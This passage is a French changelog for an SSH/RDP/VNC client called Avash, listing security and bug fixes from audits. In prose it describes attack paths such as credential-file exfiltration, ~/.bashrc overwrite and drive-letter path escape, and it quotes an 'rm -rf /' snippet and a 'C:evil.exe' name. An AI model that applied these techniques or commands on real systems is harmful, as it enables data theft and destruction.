  longueur annoncée, plafonnée à 1 Kio, aux quatre endroits qui la reçoivent
  (refus RFB en clair, refus sous VeNCrypt, et les deux refus de connexion émis
  avant même la demande de mot de passe). Une fin de flux prématurée reste un
  refus.
- **Un chemin local fourni à un transfert SFTP passe par les mêmes gardes que
  les autres accès au disque.** `sftp_download` acceptait un chemin de
  destination imposé tel quel, sans exiger qu'il soit absolu ni qu'il soit
  libre, alors que le téléchargement se termine par un `rename()` qui remplace
  sa cible sans un mot : depuis la webview, un appel direct pouvait écrire le
  contenu d'un serveur choisi par-dessus `~/.bashrc`. `sftp_upload` lisait de
  même n'importe quel chemin. Le chemin de destination doit désormais être
  absolu et reçoit un nom libre s'il est déjà pris, comme le chemin dérivé du
  nom distant ; la source d'un envoi doit être absolue et exister. Rien ne
  change à l'usage : l'application ne fournit jamais de destination imposée, et
  les envois viennent de la boîte de sélection ou du glisser-déposer.
- **Une commande de plus retirée de la surface offerte à la webview.**
  `enregistrement_en_cours` livrait le chemin absolu du fichier d'enregistrement
  de n'importe quel onglet, et aucun appel du front ne l'utilisait : le front
  suit son état d'enregistrement par les retours de `enregistrement_demarrer` et
  `enregistrement_arreter`. La règle « une commande qui ne sert pas ne
  s'enregistre pas » était écrite en commentaire, mais rien ne la faisait
  respecter ; un contrôle compare désormais la liste exposée aux appels du front
  à chaque `check.sh`.
- **Seuls les fichiers que l'utilisateur a désignés peuvent partir vers un
  serveur.** Exiger d'un envoi SFTP un chemin absolu et existant (point
  précédent) ne fermait pas la porte : `~/.ssh/id_ed25519` est absolu et
  existant, et l'offre de fichiers au bureau distant recevait ses chemins du
  front par le WebSocket du processus RDP, que tout script de la webview atteint
  avec le jeton. Ce que le front sait d'un fichier à envoyer, il le tient de
  deux gestes que le natif voit passer : la boîte de sélection, désormais
  ouverte par le natif (`choisir_fichiers_locaux`), et le dépôt d'un fichier sur
  la fenêtre, que tao signale au natif avant la webview. Les deux retiennent le
  chemin ; `sftp_upload` n'accepte plus que ce qui a été retenu, et le processus
  de bureau distant reçoit chaque désignation sur son entrée standard (`AUTORISE
  <chemin>`) et refuse d'offrir tout autre chemin, sans même le lire. Un script
  qui invente un chemin n'a jamais été vu le désigner. Le champ « dossier
  partagé » d'un bureau RDP, que l'on peut aussi saisir à la main et qui reste
  visible dans le formulaire, garde sa boîte JavaScript.

### Corrigé

- **Une copie d'hôte à hôte interrompue ne détruit plus le fichier qu'elle
  remplace.** Le relais SFTP (« Copier vers un autre hôte », sans passer par le
  disque du poste) créait le fichier chez la cible, donc le tronquait, avant
  de lancer ses bandes de copie. Annulé d'un clic ou coupé par le réseau, il
  laissait à la place de l'homologue déjà présent un fragment troué (les bandes
  écrivent à des décalages disjoints), sans carte de reprise ni le moindre
  avertissement ; la copie de dossier, qui fusionne volontairement, passait par
  là à chaque resynchronisation. Comme le téléchargement et l'envoi, le relais
  écrit désormais dans un `.part` chez la cible et ne le promeut sur le nom
  définitif qu'une fois tous les octets arrivés : le fichier remplacé reste
  entier jusque-là, et un relais interrompu ne laisse rien. Deux conséquences
  visibles : un `.part` apparaît chez la cible pendant la copie, et une copie
  unitaire (qui refuse d'écraser) refuse aussi de détruire un `.part` déjà
  présent, car un tel fichier peut porter les seuls octets complets d'une copie
  dont la promotion avait échoué.
- **Une directive répétée dans un même bloc `Host` est lue comme `ssh` la lit :
  la première l'emporte.** La règle « la première valeur obtenue est retenue »
  d'OpenSSH n'était appliquée qu'ENTRE blocs. À l'intérieur d'un bloc, chaque
  directive écrasait la précédente : un `Host prod` recollé à la main portant
  `User adrien` puis `User root` faisait afficher, pré-remplir et connecter
  Avash en « root », là où `ssh prod` se connecte en « adrien », et rien ne
  signalait l'ambiguïté. `HostName`, `User`, `Port`, `IdentityFile`,
  `ProxyJump` et les conventions `#Tags:` / `#Folder:` gardent désormais leur
  première occurrence, à la liste comme à la résolution. Une valeur vide ne
  compte pas pour une première valeur : un résidu de fusion (`HostName` sans
  argument, `User ""`) est ignoré au profit de la ligne valide qui suit, comme
  l'était déjà un `Port 0`. Conséquence visible : pour un bloc à directives
  dupliquées, la valeur montrée et utilisée change, de la dernière à la
  première.

- **Couper le partage de presse-papiers en plein collage ne laisse plus
  l'explorateur d'en face suspendu.** Quand le distant réclamait le morceau
  suivant d'un fichier offert (`FileContentsRequest`) et que le partage venait
  d'être désactivé depuis l'interface, la requête était purement abandonnée :
  aucune réponse ne partait pour ce flux, ni les octets ni une erreur, et le
  serveur RDP restait à attendre jusqu'à l'expiration de son propre délai. Le
  chemin texte, lui, refermait déjà l'échange par une
  `FormatDataResponse::new_error`. Le partage coupé répond désormais de la même
  façon pour les fichiers, par une `FileContentsResponse` d'erreur sur le flux
  demandé : le collage échoue tout de suite et proprement, au lieu de figer le
  gestionnaire de fichiers distant.
- **Renommer un hôte ne peut plus créer un doublon d'un alias déclaré dans un
  fichier `Include`.** L'ajout vérifiait l'unicité de l'alias sur la
  configuration complète, fichiers inclus résolus ; le renommage ne regardait
  que `~/.ssh/config` lui-même. Un alias déjà défini dans un fichier inclus
  passait donc, et `ssh` tranchait ensuite entre les deux blocs par sa règle du
  premier trouvé, sans que rien ne signale l'ambiguïté. Les deux chemins
  partagent maintenant le même contrôle.
- **Une commande distante tuée par un signal n'est plus rapportée comme
  réussie.** `run` et `run_borne` (déploiement de clé, sonde d'OS, commandes
  rapides) ignoraient le message `exit-signal` et rendaient le code 0 par défaut
  quand le canal se fermait sans statut : une commande tuée par l'OOM du serveur
  ou un `kill -9` passait pour un succès, sortie tronquée comprise. Le correctif
  déjà appliqué à la copie directe (0.10.0) est porté ici : un signal devient
  une erreur nommée, un canal fermé sans statut aussi. La sonde d'OS, qui passe
  par là, ignore désormais un serveur qui fermerait sans statut au lieu d'en
  déduire un faux succès.
- **La copie directe interrompue par un signal referme bien son canal.** Dans
  `run_avec_agent`, le bras qui traitait `exit-signal` sortait de la fonction
  avant la fermeture du canal, seul chemin de sortie à le faire : le serveur
  gardait un canal ouvert et alimenté jusqu'à la fin de la session. Le signal
  est maintenant noté, puis l'erreur rendue après la fermeture, comme partout
  ailleurs ; l'annulation par l'utilisateur garde la priorité sur le signal pour
  que l'interface reçoive son marqueur.
- **Un `~/.ssh/known_hosts` qui n'est pas un fichier ordinaire ne gèle plus la
  connexion.** La vérification de la clé d'hôte lisait le fichier de façon
  synchrone depuis le fil qui mène la négociation ; un tube nommé à sa place
  suspendait cette lecture dans le noyau jusqu'à ce qu'un écrivain se présente,
  c'est-à-dire jamais : onglet figé, sans erreur ni délai. Un simple `stat`
  écarte désormais tout ce qui n'est pas un fichier ordinaire avant de l'ouvrir,
  et le refuse comme illisible. Conséquence assumée : un `known_hosts` pointé
  sur `/dev/null`, manière de désactiver la vérification, passait pour un
  fichier vide et acceptait toute clé ; il est maintenant refusé.
- **L'affichage en biais sur xrdp est aussi corrigé en 8 bits.** Le correctif
  qui retire le remplissage de fin de ligne d'un bitmap RLE plus large que son
  rectangle couvrait les profondeurs 15, 16 et 24 bits, pas le chemin 8 bits à
  palette. Les quatre formats passent désormais par la même fonction, qui ne
  peut plus en oublier un.
- **Le verdict sur un `known_hosts` inexploitable nomme sa cause.** « existe
  mais n'est pas lisible » couvrait aussi bien un fichier aux droits retirés
  qu'un tube nommé, un socket ou un `known_hosts` pointé sur `/dev/null`, alors
  que le geste de réparation diffère (`chmod` d'un côté, retirer et recréer de
  l'autre). Le message distingue désormais « n'est pas un fichier ordinaire
  (tube nommé, socket, périphérique ou répertoire) » de « n'est pas lisible
  (droits du fichier ?) ».

### Chaîne d'intégration et garde-fous

Trois durcissements tirés des deux ratés de la 0.10.0 (publiée pendant que le
fuzzing et gitleaks rougissaient sur le même commit, puis un contrôle négatif
oublié dans une source Rust attrapé de justesse).

- **La publication attend la sécurité.** Le workflow Release rejoue désormais,
  avant de publier, les deux contrôles rapides qui ont mordu : gitleaks sur
  l'historique et une campagne de fuzz sur toutes les cibles. Le job `publier`
  dépend de ce job `securite` en plus du build ; CodeQL, long et déjà planifié,
  reste au workflow Sécurité.
- **Le fuzzing joue toutes les cibles.** `fuzz/fuzz.sh` s'arrêtait à la première
  cible qui plantait : la chaîne de la 0.10.0 a rougi sur `config_ssh` sans rien
  dire des six autres. Toutes sont jouées, les échecs nommés à la fin.
- **La garde couvre le Rust.** `scripts/guard.sh` proscrit désormais dans les
  sources Rust (hors paquets portés) un marqueur de contrôle négatif laissé en
  place, où qu'il soit, et les macros `dbg!` / `todo!` hors commentaires. Un
  `break false, // CONTROLE NEGATIF` avait survécu au format, à clippy et aux
  tests unitaires.

Chaque point a son contrôle reproductible dans `scripts/tests/`, branché dans
`check.sh`, et vérifié en contrôle négatif.

L'audit du 9 septembre 2026 en ajoute d'autres, du même genre : des contrôles
qui existaient sur le papier sans mordre.

- **Le fuzzing joue les neuf cibles, pas sept.** `fuzz/fuzz.sh` portait sa liste
  en dur, en retard sur `fuzz/Cargo.toml` : `glob_match_pur` et `osinfo`
  n'étaient que compilées sur les PR, jamais secouées. La liste se lit désormais
  dans `Cargo.toml`, et un contrôle exige que chaque cible déclarée soit jouée.
- **La cible ClearCodec peut atteindre le plafond anti-OOM.** Ses côtés étaient
  tirés sur 7 bits, donc bornés à 128 pixels : la garde `MAX_DECODE_DIM` (8192
  par axe, posée contre un serveur hostile) était hors d'atteinte de la
  campagne, et sa disparition n'aurait fait rougir personne. Chaque côté se tire
  sur 16 bits, et c'est la surface qui est bornée.
- **La cible `reg_query` dit ce qu'elle couvre.** Les campagnes tournent sous
  Linux, où le décodage des pages de code Windows prend son repli UTF-8 : la FFI
  vers `MultiByteToWideChar`, la partie délicate, n'y est jamais exercée. Le
  commentaire le dit désormais, et un test `cfg(windows)` joue à la main, dans
  le job Windows de la chaîne, les cas limites que le fuzzing ne peut pas
  atteindre (entrée longue, octet non attribué, octet nul).
- **Un lancement manuel du workflow Release sur un tag ne publie plus.** Le job
  `publier` ne testait que la référence : le bouton « Run workflow », prévu pour
  essayer un build sans créer de tag, laissait choisir un tag déjà publié et
  republiait pour de bon, artefacts et `latest.json` signé réécrits sous les
  utilisateurs. L'événement est vérifié en plus de la référence.
- **La garde Rust couvre `fuzz/fuzz_targets`.** Seul code Rust du dépôt que rien
  ne relisait (hors espace de travail, compilé en nightly seulement), et
  pourtant l'endroit même où l'on pose un `dbg!()` pour comprendre un plantage
  trouvé par cargo-fuzz.
- **L'allowlist gitleaks correspond à la valeur exacte.** La regex du jeton
  factice de test n'était pas ancrée ; gitleaks l'évaluant en correspondance
  libre, toute vraie clé contenant cette suite était blanchie. Mesuré avec le
  vrai gitleaks : le jeton factice reste muet, une clé de trente-six caractères
  qui contient le motif est de nouveau signalée.
- **`secrets/` et `.sops.yaml` sont exclus par le `.gitignore` versionné**, plus
  seulement par le `.git/info/exclude` propre à un clone : sur une machine
  reconstruite, un `git add -A` n'aurait rencontré aucun garde-fou.
- **L'aide d'identifiants sops échoue franchement.** Quand `sops -d` échouait
  (clé age absente, clé rotée sans réencoder le fichier), elle rendait des
  identifiants vides avec un code de sortie 0 : git les présentait à l'hébergeur
  et l'utilisateur lisait « échec d'authentification » au lieu de « ta clé de
  déchiffrement manque ». Le contrôle rejoue l'échec avec un faux `sops`, sans
  aucun secret réel.
- **`deny.toml` ne porte plus d'exception fantôme.** L'entrée `ignore` pour
  RUSTSEC-2024-0429 (glib) ne correspondait à rien pour cargo-deny, qui ne
  rapproche pas un avis « par fonction » de la version présente et répondait
  `advisory-not-detected` : elle ne protégeait rien tout en laissant croire à
  une vigilance. La vraie exception vit dans `.cargo/audit.toml`, où
  cargo-audit, lui, rencontre l'avis ; un contrôle refuse désormais toute entrée
  `ignore` que cargo-deny ne rencontre pas dans le graphe, et le contrôle de
  centralisation du 8 septembre, qui exigeait l'égalité stricte des deux listes,
  accepte un écart à condition qu'il soit écrit dans `deny.toml`.
- **`serialport` passe en 4.10.1.** La 4.10.0 a été retirée de crates.io par son
  auteur (compilation cassée sous Linux/PowerPC) ; `cargo audit` et `cargo deny`
  le signalaient à chaque passage sans qu'aucune décision soit tracée, et un
  `cargo update` de routine aurait basculé sans explication.
- **Les compteurs de `docs/qualite.md` sont vérifiés jusqu'au détail.** La ligne
  « Serveurs de test » annonçait 32 avec un détail (2 + 27) qui ne faisait ni 32
  ni le compte réel (4 + 28) ; un contrôle recompte les `#[test]` des deux
  serveurs et exige que le détail et le total concordent.
- **La porte n'est plus lente deux fois.** `check.sh` complet prend un quart
  d'heure ; le hook de pré-commit rejouait ensuite clippy, tests, sidecar et
  front sur le même arbre, huit minutes de plus. `check.sh` écrit désormais,
  quand il est vert, un témoin portant l'empreinte de l'arbre validé (HEAD,
  différences suivies, fichiers non suivis : `scripts/temoin-arbre.sh`), et le
  hook accepte le commit sans rien rejouer tant que l'empreinte n'a pas bougé.
  Le moindre octet changé depuis, et tout est rejoué. La garde index/arbre reste
  première.
- **Les compteurs de tests sont vérifiés aux six emplacements.** La vitrine
  annonçait « 1233 tests » depuis des semaines ; seuls la feuille de route et
  les sous-comptes de `docs/qualite.md` avaient un contrôle. README, README
  anglais, feuille de route et les deux pages de la vitrine doivent désormais
  dire ce que le tableau de `docs/qualite.md` compte, total et par niveau.
- **La branche « renommage direct » de la promotion d'un partiel est éprouvée.**
  Depuis que le serveur SFTP de test refuse le renommage sur une cible existante
  comme OpenSSH, seule la branche « retirer puis renommer » l'était. Un segment
  « posix » du chemin rend ce serveur complaisant, et un journal des
  suppressions prouve que la cible n'est jamais retirée dans ce cas : pas un
  instant sans fichier.
- **Les tests du cœur ont quitté `lib.rs`.** Le fichier faisait 3400 lignes,
  dont 1900 de tests en quatre modules ; ils vivent dans `src/tests_lib/`, sous
  les mêmes noms de modules, et `lib.rs` revient à 1500 lignes de logique. Aucun
  test déplacé n'a changé.
- **Dependabot monte `vitest` et ses greffons ensemble.** Les PR séparées #18 et
  #19 (vitest 5, `@vitest/coverage-v8` 5) ne s'installaient pas l'une sans
  l'autre (`ERESOLVE`, toutes chaînes rouges) : un groupe `vitest` les réunit.
  La montée est faite ici, avec eslint, knip, stylelint et typescript-eslint,
  `russh` 0.63.3, `pageant` 0.2.3, `open` 5.4.3 et `claude-code-action` 1.0.216.

### Paquets

- **Le `.desktop` de Flathub annonce enfin la classe que la fenêtre émet.**
  `StartupWMClass` y valait `dev.avash.app`, l'identifiant Tauri, alors que la
  fenêtre s'enregistre sous `avash-ui` : sans `enableGTKAppId` (ni son alias
  `enable-gtk-app-id`, tous deux absents de `tauri.conf.json`), tauri passe
  `app_id: None` à tao et WM_CLASS retombe sur le nom du binaire. GNOME Shell
  et Plasma ne reliaient donc pas la fenêtre à son entrée : icône générique,
  épinglage de l'instance en cours cassé, regroupement perdu. Le `.desktop` de
  l'AUR était juste depuis le début, pour le même exécutable ; les deux sont
  maintenant tenus par le même contrôle, qui recalcule la classe attendue à
  partir des deux orthographes du drapeau. Cela corrige aussi deux traces de la
  même croyance : la note de la 0.8.0 ci-dessous, qui annonçait `dev.avash.app`
  « pour GTK et D-Bus », et le commentaire de `--own-name` dans le manifeste.
- **La fiche AppStream parle enfin du VNC.** Le résumé promettait « SSH, RDP et
  VNC », mais le corps de la description ne citait que SSH, RDP et SFTP, et
  `<keywords>` ignorait `vnc` : dans GNOME Logiciels, Discover et Flathub,
  quelqu'un cherchant un client VNC ne trouvait pas Avash, ou pouvait croire le
  mot décoratif, alors que le VNC est une fonction complète depuis la 0.3.x et
  que winget la décrivait correctement. Les deux paragraphes citent maintenant
  les bureaux VNC et le chiffrement VeNCrypt à certificat épinglé, le mot-clé
  est posé, et un contrôle exige que le corps, les mots-clés et le manifeste
  winget de la version courante couvrent tous les protocoles du résumé.
- **Le compte des droits Flathub à justifier ne se contredit plus.** La section
  Flathub de `RELEASE.md` annonçait « cinq droits qui demandent une exception »,
  les énumérait bien tous les cinq, puis refermait sur « demander les trois
  exceptions » ; le point Flathub de `docs/feuille-de-route.md` en annonçait
  trois lui aussi, et nommait les trois d'avant l'ajout de `--socket=pulseaudio`
  et `--device=all` par l'audit du 7 septembre. Le mainteneur qui suivait l'un
  ou l'autre document pour ouvrir la PR chez `flathub/flathub` laissait sans
  justification les deux droits les plus larges, ceux que le robot Flathub
  signale. Les deux documents citent désormais les cinq mêmes droits, et un
  contrôle exige que le nombre annoncé, le nombre énuméré, le nombre rappelé au
  mainteneur et les finish-args du manifeste concordent, dans les deux fichiers.

## [0.10.1] - 2026-09-08

### Corrigé

- **Un `ProxyJump` à crochets imbriqués (`[[h]:22`) ne laisse plus de crochet
  dans le nom d'hôte.** Le premier correctif de crochets IPv6 retirait un seul
  `[` ; `cargo-fuzz` a trouvé qu'une entrée pathologique en gardait un, ce qui
  faisait échouer le rebond (russh ne sait pas lire un hôte crocheté) et
  déclenchait la garde du fuzzing. Tous les crochets sont désormais retirés du
  nom d'hôte, comme le fait `cleanhostname` d'OpenSSH.

### Intégration continue

- **gitleaks : une valeur factice de test n'est plus prise pour un secret.** Le
  jeton binaire d'un test du contrôle d'accès local du processus RDP
  (`0123456789abcdef`) déclenchait la règle générique de clé d'API. Une
  `.gitleaks.toml` l'autorise explicitement, sans rien relâcher d'autre.


## [0.10.0] - 2026-09-08

### Sécurité

- **VNC sous TLS (VeNCrypt) : l'épinglage du certificat n'est plus
  contournable.** Le vérificateur TLS acceptait n'importe quelle signature de
  poignée de main (les deux `verify_tls*_signature` renvoyaient un accord sans
  condition). Comme l'épinglage porte sur la clé publique du certificat, un
  interposeur pouvait rejouer le certificat public légitime d'un serveur déjà
  connu, sans en posséder la clé privée : la connexion aboutissait et le mot de
  passe VNC partait chez lui. La signature est désormais vérifiée par le
  fournisseur cryptographique de rustls ; seule la chaîne vers une autorité
  reste volontairement non jugée, puisque c'est l'épinglage au premier contact
  qui décide de la confiance. Le RDP, lui, était protégé par la liaison de canal
  de CredSSP. Trouvé par l'audit du 7 septembre 2026.
- **Une clé d'hôte SSH `@revoked` sur un port non standard est de nouveau
  refusée.** La détection des marqueurs `@revoked` / `@cert-authority` de
  `known_hosts` ne reconnaissait pas la forme `[hôte]:port` qu'écrit OpenSSH
  pour un port non standard : la clé révoquée passait pour ne viser aucun hôte
  connu, était réapprise et acceptée. La forme crochetée est désormais comprise,
  sans tronquer un IPv6 littéral.
- **Oublier une clé d'hôte ne touche plus à celle d'un autre hôte.** Quand un
  commentaire précédait les entrées de `known_hosts`, la numérotation des lignes
  se décalait (russh ne compte pas les lignes de commentaire) et « oublier »
  retirait la clé d'un hôte voisin, dont la confiance au premier contact
  repartait de zéro, en laissant la clé visée en place. Le comptage suit
  désormais exactement celui de russh.

### Corrigé

- **Une clé privée notée `~/.ssh/…` fonctionne enfin.** Le `~` d'un
  `IdentityFile` (la forme de la quasi-totalité des configurations écrites à la
  main, et l'exemple même affiché dans le champ clé) n'était jamais développé :
  le fichier de clé restait introuvable et l'hôte inconnectable, alors que `ssh`
  s'y connectait. Le tilde est développé à la connexion (hôte enregistré, saisie
  manuelle, rebond `ProxyJump`), sans être réécrit dans le fichier, qui garde
  `~/` et reste lisible par `ssh`.
- **Éditer un hôte ne perd plus ses directives.** Modifier un hôte depuis
  l'interface réécrivait tout le bloc `Host` à partir des seules directives
  qu'Avash connaît : toute autre (`ForwardAgent`, `LocalForward`,
  `IdentitiesOnly`, `Ciphers`, commentaires…) disparaissait en silence. Ces
  directives sont désormais conservées.
- **L'avertissement de clé d'hôte changée revient à travers un rebond.** Les
  échecs de connexion étaient aplatis par le `Display` d'un `anyhow::Error`, qui
  ne montre que son contexte externe : dès qu'un `ProxyJump` était en jeu, le
  contexte « Rebond hôte:port » enterrait les marqueurs que l'interface repère
  pour proposer d'oublier une clé changée ou de saisir un mot de passe. La
  chaîne d'erreur complète est désormais transmise.
- **Un `cat` d'un fichier binaire ne fige plus l'onglet.** Le décodeur UTF-8 du
  flux du terminal ne sautait qu'une séquence invalide par bloc et différait le
  reste : sur un flot d'octets invalides, sa mémoire tampon grossissait sans
  borne (coût quadratique) jusqu'à faire tomber l'onglet, et le texte suivant un
  octet invalide n'apparaissait qu'au bloc d'après. Tout le bloc est maintenant
  décodé d'un coup, les octets invalides rendus par le caractère de
  remplacement.
- **Une copie directe interrompue n'est plus annoncée réussie.** La copie d'un
  fichier d'un hôte à un autre (scp) lisait le code de sortie de la commande
  distante, mais celui-ci valait 0 par défaut : un canal fermé sans code (lien
  coupé, processus tué) passait pour un succès. L'absence de code de sortie, ou
  une interruption par signal, est désormais une erreur.
- **Une clé dont le chemin contient une espace ne casse plus toute la
  configuration.** Une valeur avec espace (`IdentityFile C:\Users\Jean
  Dupont\…`, courant sous Windows) était écrite sans guillemets ; OpenSSH lisait
  alors « extra arguments » et rejetait toute la configuration, rendant chaque
  hôte inutilisable par `ssh`. Ces valeurs sont désormais guillemetées à
  l'écriture et déguillemetées à la lecture ; une espace est refusée pour
  `HostName`, `User` et `ProxyJump`, où rien de légitime n'en contient.
- **Une clé chiffrée par phrase de passe ne bloque plus la connexion.** Le
  chargement d'une `IdentityFile` chiffrée échouait avant même que l'agent SSH
  ou le mot de passe ne soient essayés : l'onglet se fermait alors que `ssh`
  (clé dans l'agent) fonctionnait. L'échec de chargement dégrade désormais vers
  l'agent puis le mot de passe, comme le fait OpenSSH ; la raison n'apparaît que
  dans l'erreur finale, si tout échoue.
- **Une copie relais depuis une source illisible n'écrit plus un fichier vide.**
  La copie d'un hôte à l'autre lisait la taille de la source par une opération
  dont l'échec était ignoré (valeur nulle) : un lien symbolique cassé ou un
  fichier disparu créait une cible vide annoncée « copiée », et une cible
  existante était tronquée. La source est désormais lue et ouverte avant que la
  cible ne soit créée ou modifiée.

- **Redirection de lecteur RDP : plus d'évasion hors du dossier partagé.** Un
  chemin du serveur dont le dernier composant portait un préfixe de disque
  (`\C:`, `\D:`) ou un flux ADS échappait à la racine partagée sous Windows
  (`PathBuf::push` d'un préfixe sans racine repart du répertoire courant) :
  lecture, écrasement et suppression de fichiers hors du partage. Chaque
  composant est désormais validé (ni `.`, `..`, deux-points, octet nul) avec un
  contrôle de confinement en plus.
- **Réception de fichiers par le presse-papiers RDP : plus d'écriture hors du
  dossier.** Un nom annoncé « C:evil.exe » ou un composant « D: » échappait de
  la même façon au dossier de réception ; et le fichier de travail `.part`
  tronquait un fichier existant du poste (un téléchargement Firefox en cours de
  même nom). Les noms sont confinés et le fichier de travail ne peut plus
  écraser un fichier présent.
- **Canal graphique RDP : un serveur ne peut plus faire allouer 17 Gio.** Un
  `RDPGFX_RESET_GRAPHICS` annonçant une taille absurde (65535×65535) contournait
  le plafond 8192×8192 appliqué ailleurs et tuait le processus de bureau (déni
  de service pilotable par le serveur). Cette taille passe désormais par le même
  garde-fou.
- **VNC : le presse-papiers du poste ne part plus au serveur sans geste.** Le
  presse-papiers local (souvent un mot de passe fraîchement copié) était poussé
  au serveur VNC dès la connexion et à chaque focus, en clair en RFB classique.
  L'envoi suit désormais un geste de collage, comme en RDP.
- **VNC : plus de repli silencieux en clair pour un serveur connu sous TLS.** Un
  serveur déjà épinglé sous VeNCrypt pouvait retomber en RFB clair si un
  interposeur retirait le type de sécurité 19 de la liste annoncée : le client
  livrait alors sa réponse au défi puis toute la session en clair, sans consulter
  l'empreinte. La connexion est refusée avant tout envoi (modèle HSTS).
- **VNC : un type de sécurité inconnu ne fait plus échouer la connexion.** Un
  serveur annonçant, à côté d'un type connu (VncAuth), un type hors de
  l'énumération du client (partage d'écran macOS ARD, UltraVNC MS-Logon)
  faisait tout échouer, alors que le protocole veut qu'on ignore l'inconnu.
- **VNC : le bureau ne reste plus figé après une mise à jour sans pixels.** Une
  FramebufferUpdate sans rectangle (changement de résolution d'un invité
  QEMU/Xvnc) laissait le client ne plus jamais redemander d'image.
- **Bureau RDP : une connexion refusée n'entraîne plus de seconde tentative.**
  Sous la politique « Observer », un refus (mot de passe faux, délai NLA,
  certificat changé) était pris pour un serveur ne dessinant que par le canal
  graphique, déclenchant une seconde authentification avec le même mot de passe
  (double 4625 côté serveur) et une inscription parasite de l'hôte.
- **Son du bureau RDP : le bon format audio est joué.** Le format d'un bloc
  d'onde était résolu contre notre liste fixe alors que l'indice du serveur vise
  la liste envoyée par le client, dont l'ordre varie d'un lancement à l'autre.
- **Snippet « insérer sans valider » : plus rien ne s'exécute avant relecture.**
  Un snippet multi-lignes envoyait chaque saut de ligne comme une Entrée et
  exécutait toutes les commandes sauf la dernière (un `stop / rm -rf / start`
  lançait `stop` et `rm`). L'insertion passe désormais par le collage entre
  crochets, que le shell distant n'exécute qu'à la validation de l'utilisateur.
- **Mise à jour intégrée : plus de fausse proposition sur les paquets Linux.**
  Sur deb, rpm, AUR et Flathub, la vérification proposait une mise à jour puis
  échouait après avoir téléchargé l'AppImage (le manifeste ne servait que cette
  cible). Le workflow publie désormais les cibles deb et rpm signées, et
  l'application renvoie au gestionnaire de paquets là où l'installation intégrée
  est impossible.

### Vague des constats moyens (audit du 7 septembre 2026)

Soixante-treize constats de sévérité moyenne, corrigés par voie (cœur, interface,
processus RDP, front, chaîne), chacun avec le test qui l'aurait vu et un contrôle
négatif ; check.sh et la suite bout en bout au vert.

- **Robustesse du processus RDP face à un serveur hostile.** Bornage des
  allocations pilotables par le serveur, jusque-là sans plafond ou contournant
  celui existant : nombre et taille des surfaces EGFX, ResetGraphics, cache de
  surfaces (en octets, pas seulement en entrées), réassemblage du presse-papiers,
  nom du bureau VNC (ServerInit), longueur d'une correspondance ZGFX et indice de
  palette ZRLE/TRLE (portages `vendor/`). Un rectangle EGFX hors image ne fait
  plus paniquer le sidecar (bornage à l'image). Un fichier spécial (FIFO) ou un
  motif DOS récursif dans le lecteur partagé ne fige plus son fil.
- **Sécurité.** Le durcissement WebKit retire aussi `WEBKIT_INSPECTOR_HTTP_SERVER` ;
  le canal d'agent ouvert le temps d'une commande est bien refermé ; un fichier
  d'empreintes illisible n'est plus traité comme « aucun serveur connu » (fin de
  TOFU silencieuse) et sa mise à jour est atomique ; `set_readonly(false)` ne rend
  plus un fichier accessible en écriture à tous les comptes ; le presse-papiers du
  poste ne part au bureau distant (RDP et VNC) que sur un geste.
- **Justesse.** Import : une même clé `.ppk` partagée par plusieurs sessions est
  convertie une fois et rattachée à tous ; un bureau MobaXterm sans utilisateur ne
  fait plus échouer l'import ni le dupliquer. Trousseau : modifier ou supprimer un
  alias ne déplace ni n'oublie plus le secret d'un autre alias visant le même
  compte. SFTP : téléchargement et envoi ne remplacent plus un fichier existant
  sans prévenir ; une reprise ne promeut plus un `.part` tronqué. La configuration
  applique les valeurs par défaut d'un bloc `Host *` comme `ssh`, et une réécriture
  ne mange plus le commentaire du bloc suivant. La sonde de santé borne sa
  résolution DNS.
- **Interface et accessibilité.** Le panneau SFTP est pilotable au clavier
  (flèches, Entrée, Maj+F10) ; le focus est visible sur les interrupteurs
  segmentés ; le thème clair corrige les couleurs des messages de modale ; la
  bascule de langue met à jour les libellés restés figés ; la perte de focus
  relâche les touches maintenues côté distant ; le glisser-déposer d'un hôte sur
  lui-même ne le renvoie plus à la racine. Un échec de tunnel, une clé i18n
  manquante et un diagnostic RDP effacé trop tôt sont désormais montrés.
- **Chaîne d'intégration et tests.** L'échec de Vitest en CI n'est plus masqué
  (pipefail) ; le corpus de fuzz est conservé et rejoué ; le stockage web est
  remis à zéro entre fichiers E2E ; plusieurs scénarios (palette, enregistrement,
  visuel) et tests unitaires (TOFU RDP, jeton du canal local, canal d'agent
  refusé) ne peuvent plus passer à tort. La redirection d'agent tente Pageant sous
  Windows ; `puttygen` ne fait plus clignoter de fenêtre ; le manifeste Flathub
  ouvre le son et les périphériques série.

### Vague des constats bas (audit des 7-8 septembre 2026)

Cent-neuf constats de sévérité basse, corrigés par voie, chacun avec le test ou
le contrôle reproductible qui l'aurait vu ; check.sh et la suite bout en bout au
vert. Pour l'essentiel : finitions d'accessibilité et d'ergonomie, cohérence de
la documentation, hygiène des tests, petits écarts de plateforme.

- **Accessibilité et ergonomie.** Rôles et libellés ARIA de la palette et des
  interrupteurs segmentés ; vérification des mises à jour atteignable au clavier ;
  contrastes du thème clair ; messages d'erreur rendus visibles ; menus au
  clavier sans fuite d'écouteur ; diagnostic Windows qui reconnaît Pageant.
- **Cohérence de la documentation, rendue vérifiable.** Une quarantaine de
  contrôles reproductibles ajoutés (`scripts/tests/`) et branchés dans check.sh :
  compteurs de scénarios et de couverture accordés entre la feuille de route, les
  README (français et anglais, même structure), `docs/qualite.md`, `CONTRIBUTING`
  et `e2e/README` ; versions cohérentes dans tous les manifestes ; justifications
  des exceptions d'audit ; permissions Flathub ; emplacements de version au
  release. Le README anglais porte désormais la même section Documentation.
- **Hygiène des tests.** Plusieurs tests rendus discriminants ou isolés : un test
  « en parallèle » qui ne l'était pas, un `known_hosts` partagé réécrit pendant
  que d'autres tests y apprennent, un dernier utilisateur porté par serveur plutôt
  qu'en global, l'absence de fichier temporaire observée pendant le transfert et
  non après coup, un garde de lisibilité qui n'exerçait pas sa fonction.
- **Outillage.** `fuzz.sh` montre la fin du journal quand la compilation échoue ;
  le tableau des cibles du README de fuzz se rend en entier ; divers scripts de
  la chaîne durcis (sortie par identifiant, mot de passe RDP par l'entrée
  standard, détachement des conteneurs du parc).

Compteurs de tests à jour : 623 Rust, 614 dans les paquets portés, 273 front,
74 scénarios bout en bout — 1584 au total.

## [0.9.2] - 2026-09-06

- **Un fichier offert au bureau distant juste après en avoir reçu un n'échoue
  plus.** Le canal du presse-papiers met quelques PDU à revenir à l'état prêt
  après un collage ; une offre déposée dans cet intervalle était refusée
  (« clipboard channel is not in Ready state »), vu en intégration continue
  sur le scénario des fichiers RDP. L'offre attend désormais le canal, jusqu'à
  trois secondes, et l'accusé part quand elle est annoncée ; passé le délai,
  l'erreur est dite.
